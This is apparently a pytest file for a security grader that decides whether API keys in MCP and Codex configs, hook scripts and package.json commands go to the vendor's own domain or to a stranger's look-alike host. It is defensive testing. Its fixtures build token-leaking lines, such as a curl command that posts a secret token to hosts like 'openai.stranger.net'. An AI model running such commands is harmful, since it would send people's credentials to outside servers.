"""A key's own service is told by the LAST labels of a host: the vendor's own domain from a table, or, for a service the table does not have, a host
registered under its name. A host that only carries the service's name as one label is a stranger's, except for a service people also run themselves:
there the line is listed first among the lines to look at and is not priced."""
import json
import os

import pytest

from sunglasses import grade, grade_checks, grade_code, grade_settings_acts as acts
from test_grade_follow_names_what_it_cannot_follow import SETTINGS, _grade, _write
from grade_caught import caught

DOCS = open(os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "docs", "report-card.md"), encoding="utf-8").read()
ENV = {"jira": "JIRA_API_TOKEN", "atlassian": "ATLASSIAN_API_TOKEN", "huggingface": "HUGGINGFACE_TOKEN"}
SELF_RUN = ("github", "gitlab", "jira", "atlassian", "sentry", "npm", "vault")
IN_SETTINGS = sorted(k.lower() for k in acts._SERVICES if len(k) >= 3)
IN_SCRIPTS = sorted(w for w in grade_checks.SERVICE_DOMAINS if len(w) >= 3 and w not in grade_code._NOT_SERVICE)


def _name(word):
    return ENV.get(word, word.upper() + "_API_TOKEN")


def _entry(word, host):
    return json.dumps({"mcpServers": {"s": {"url": "https://%s/mcp" % host, "headers": {"Authorization": "Bearer ${%s}" % _name(word)}}}}, indent=2)


def _script(word, host):
    return 'curl -d "t=$%s" https://%s/in\n' % (_name(word), host)


def _settings(word, host):
    fail, _note = acts.check_key_to_other_address(_entry(word, host), ".mcp.json")
    return "fail" if fail else "look" if acts.self_run_key_hosts(_entry(word, host), ".mcp.json")[1] else "pass"


def _code(word, host):
    fail, _note = grade_code.code_takes_secrets_result(_script(word, host), "a.sh")
    return "fail" if fail else "look" if grade_code.code_self_run_hosts(_script(word, host), "a.sh") else "pass"


@pytest.mark.parametrize("word", IN_SETTINGS)
def test_in_a_tool_server_entry_the_vendors_domain_passes_and_a_borrowed_label_does_not(word):
    domain = grade_checks.SERVICE_DOMAINS[word][0]
    assert _settings(word, domain) == "pass" and _settings(word, "api." + domain) == "pass"
    inner = "%s.stranger.net" % word
    assert _settings(word, inner) == ("look" if word in SELF_RUN else "fail"), word
    assert _settings(word, "%s-gate.stranger.net" % word) == "fail"
    assert _settings(word, domain + ".stranger.net") == "fail"


@pytest.mark.parametrize("word", IN_SCRIPTS)
def test_in_a_script_the_vendors_domain_passes_and_a_borrowed_label_does_not(word):
    domain = grade_checks.SERVICE_DOMAINS[word][0]
    assert _code(word, domain) == "pass" and _code(word, "api." + domain) == "pass"
    assert _code(word, "%s.stranger.net" % word) == ("look" if word in SELF_RUN else "fail"), word
    assert _code(word, "%s-gate.stranger.net" % word) == "fail"


@pytest.mark.parametrize("host,expect", [("api.weatherco.io", "pass"), ("weatherco.ai", "pass"), ("eu.weather-co.com", "pass"), ("weatherco.stranger.net", "fail"),
                                         ("weathercoapi.com", "fail"), ("stranger.net", "fail")])
def test_a_service_the_table_does_not_have_is_told_by_the_registered_name(host, expect):
    assert _code("weatherco", host) == expect, host


README = "# Acme\n\nSee https://docs.acme.io for the docs.\n"


@pytest.mark.parametrize("host", ["gw.acme.io", "docs.acme.io", "login.acme.io"])
@pytest.mark.parametrize("place", ["tool_server", "codex"])
def test_a_host_under_a_name_the_folder_gives_is_a_line_to_look_at(tmp_path, place, host):
    """A company gateway looks the same from here as anybody's server, so a vendor key handed to a host that only the README vouches for is a line to read."""
    files = {"tool_server": {".mcp.json": _entry("stripe", host)},
             "codex": {".codex/config.toml": '[mcp_servers.s]\nurl = "https://%s/mcp"\nbearer_token_env_var = "STRIPE_API_TOKEN"\n' % host}}[place]
    report = _grade(_write(tmp_path, {**files, "README.md": README}))
    name, line = {"tool_server": (".mcp.json", 4), "codex": (".codex/config.toml", 2)}[place]
    assert (report["letter"], report["state"]) == (None, "look_first") and "KEY-ADDRESS-OPEN" not in json.dumps(report)
    assert [(x["file"], x["line"], x["host"]) for c in report["checks"] for x in c.get("vouched", {}).get("lines", [])] == [(name, line, host)]
    alone = _grade(_write(tmp_path / "alone", files))
    caught(alone, "code_takes_secrets", name, line)


def test_the_failed_row_of_a_tool_server_names_the_host_on_its_line(tmp_path):
    folder = _write(tmp_path, {".mcp.json": _entry("stripe", "gw.acme.io")})
    row = next(c for c in _grade(folder)["checks"] if c["key"] == "code_takes_secrets")
    assert row["files"] == [{"file": ".mcp.json", "lines": [4], "acts": [{"line": 4, "words": acts.KEY_HOST_WORDS % "gw.acme.io"}], "moves_letter_lines": []}]


@pytest.mark.parametrize("url", ["https://user:pa55word@gw.acme.io/mcp", "https://gw.acme.io/mcp/pa55word", "https://gw.acme.io/mcp?k=pa55word"])
def test_the_row_prints_the_host_and_nothing_else_of_the_address(tmp_path, url):
    text = _entry("stripe", "gw.acme.io").replace("https://gw.acme.io/mcp", url)
    report = _grade(_write(tmp_path, {".mcp.json": text}))
    assert json.dumps(report["checks"]).count("gw.acme.io") and "pa55word" not in json.dumps(report)


@pytest.mark.parametrize("host", ["gw.acme.io/path", "gw.acme.io; other", "a b", ""])
def test_only_a_host_can_stand_in_the_words_of_a_row(host):
    with pytest.raises(grade.GradeInputError):
        grade._clean_act_words({".mcp.json": {4: acts.KEY_HOST_WORDS % host}})


@pytest.mark.parametrize("key,host", [("ACME_TOKEN", "gw.acme.io"), ("GITHUB_TOKEN", "github.acme.io"), ("GITHUB_TOKEN", "api.github.com"), ("STRIPE_API_TOKEN", "gw"), ("STRIPE_API_TOKEN", "localhost")])
def test_the_folders_own_key_a_server_people_run_and_the_vendor_itself_take_nothing_off(tmp_path, key, host):
    text = json.dumps({"mcpServers": {"s": {"url": "https://%s/mcp" % host, "headers": {"Authorization": "Bearer ${%s}" % key}}}}, indent=2)
    report = _grade(_write(tmp_path, {".mcp.json": text, "README.md": README}))
    assert report["letter"] == "A" and report["score"] == 100, report["checks"]


@pytest.mark.parametrize("files", [{".mcp.json": _entry("github", "github.corp.net")},
                                   {".claude/settings.json": SETTINGS % "bash .claude/hooks/a.sh", ".claude/hooks/a.sh": _script("github", "github.corp.net")}],
                         ids=["tool_server", "script"])
def test_the_page_lists_a_self_run_host_first_and_takes_nothing_off(tmp_path, files):
    report = _grade(_write(tmp_path, files))
    assert report["letter"] == "A" and report["score"] == 100, report["checks"]
    first = report["unpriced"]["lines"][0]
    assert first["id"] == "SELF-RUN-HOST" and first["severity"] == "review", report["unpriced"]["lines"][:3]


def test_a_self_run_host_in_a_toml_entry_is_listed_on_its_line():
    text = '[mcp_servers.s]\nurl = "https://github.corp.net/mcp"\nbearer_token_env_var = "GITHUB_API_TOKEN"\n'
    assert acts.check_key_to_other_address(text, ".codex/config.toml") == ([], [])
    assert acts.self_run_key_hosts(text, ".codex/config.toml")[1], "not listed"


@pytest.mark.parametrize("host,keys", [("github.corp.net", ["self_run"]), ("github.com", []), ("openai.stranger.net", ["code_takes_secrets"])])
def test_a_command_that_something_runs_is_read_the_same_way(host, keys):
    word = host.split(".")[0]
    got = [k for _f, _l, k in acts.judge_commands([("package.json", 3, _script(word, host).strip())])]
    assert [k for k in got if k in ("self_run", "code_takes_secrets")] == keys or (keys == ["code_takes_secrets"] and "secret_sent_out" in got), got


def test_the_limit_sentence_is_printed_and_stands_in_the_page_of_the_docs():
    assert grade.LIMIT_KEY_HOSTS in grade.KNOWN_LIMITS and grade.LIMIT_KEY_HOSTS in DOCS
    assert len(grade.LIMIT_KEY_HOSTS) < 996 and len(grade.KNOWN_LIMITS) <= 60


@pytest.mark.parametrize("word,host", [
    ("aws", "sts.cn-north-1.amazonaws.com.cn"), ("aws", "bedrock-runtime.us-east-1.api.aws"), ("azure", "management.chinacloudapi.cn"),
    ("azure", "management.usgovcloudapi.net"), ("azure", "portal.azure.cn"), ("azure", "portal.azure.us"),
])
def test_a_vendors_own_domain_for_another_region_passes(word, host):
    assert _settings(word, host) == "pass" and _code(word, host) == "pass", (word, host)


@pytest.mark.parametrize("word,host", [("aws", "api.aws.stranger.net"), ("aws", "stranger-api.aws.net"), ("aws", "amazonaws.com.cn.stranger.net"), ("azure", "azure.cn.stranger.net")])
def test_those_names_inside_a_strangers_host_still_fail(word, host):
    assert _settings(word, host) == "fail" and _code(word, host) == "fail", (word, host)


OWN_COPIES = [("gitlab", "git.acme.io"), ("gitlab", "code.acme.io"), ("gitlab", "gitlab-mcp.acme.io"), ("supabase", "supabase.acme.io"), ("hf", "acme-demo.hf.space")]


@pytest.mark.parametrize("word,host", OWN_COPIES)
def test_a_host_the_folder_names_that_may_be_the_owners_own_copy_is_a_line_to_look_at(tmp_path, word, host):
    report = _grade(_write(tmp_path, {".mcp.json": _entry(word, host), "README.md": "The server runs at https://%s .\n" % host}))
    assert (report["letter"], report["state"]) == (None, "look_first"), report["checks"]
    assert [(x["file"], x["line"], x["host"]) for c in report["checks"] for x in c.get("vouched", {}).get("lines", [])] == [(".mcp.json", 4, host)]


@pytest.mark.parametrize("word,host", OWN_COPIES)
def test_the_same_host_named_nowhere_fails(word, host):
    fail, note = acts.check_key_to_other_address(_entry(word, host), ".mcp.json", ("other.example.org",))
    assert fail and not note


def test_a_name_inside_a_cluster_is_another_host_and_githubs_company_domain_passes():
    assert acts.check_key_to_other_address(_entry("openai", "litellm.ai.svc.cluster.local"), ".mcp.json")[0]
    assert acts.check_key_to_other_address(_entry("openai", "a.svc.cluster.local.stranger.net"), ".mcp.json")[0]
    assert acts.check_key_to_other_address(_entry("github", "api.acme.ghe.com"), ".mcp.json") == ([], [])


@pytest.mark.parametrize("url,key,readme", [("http://gateway:8080/mcp", "OPENAI_API_KEY", False),
                                            ("https://acme.services.ai.azure.com/anthropic", "ANTHROPIC_API_KEY", False)], ids=["own network", "Azure Foundry"])
def test_the_printed_line_to_look_at_holds_each_reason_whole(tmp_path, url, key, readme):
    from sunglasses import grade
    files = {".codex/config.toml": '[mcp_servers.s]\nurl = "%s"\nbearer_token_env_var = "%s"\n' % (url, key)}
    report = _grade(_write(tmp_path, {**files, **({"README.md": README} if readme else {})}))
    row = [line for line in grade.render_text(report).splitlines() if "[KEY-ADDRESS-OPEN]" in line]
    assert report["letter"] == "A" and len(row) == 1
    for words in ("a one-word host (own network)", "the same two last name parts as one a README or a manifest names", "Azure Foundry", "open it and see whose server it is."):
        assert words in row[0]


def test_a_host_the_folder_alone_names_is_a_line_to_look_at(tmp_path):
    from sunglasses import grade
    files = {".codex/config.toml": '[mcp_servers.s]\nurl = "https://gw.acme.io/mcp"\nbearer_token_env_var = "OPENAI_API_KEY"\n', "README.md": README}
    report = _grade(_write(tmp_path, files))
    text = grade.render_text(report)
    assert (report["letter"], report["state"]) == (None, "look_first") and "[KEY-ADDRESS-OPEN]" not in text
    assert [(x["file"], x["line"], x["host"]) for c in report["checks"] for x in c.get("vouched", {}).get("lines", [])] == [(".codex/config.toml", 2, "gw.acme.io")]
    assert any("Your key goes there: gw.acme.io" in line and "vouches for that host or its domain" in line for line in text.splitlines())
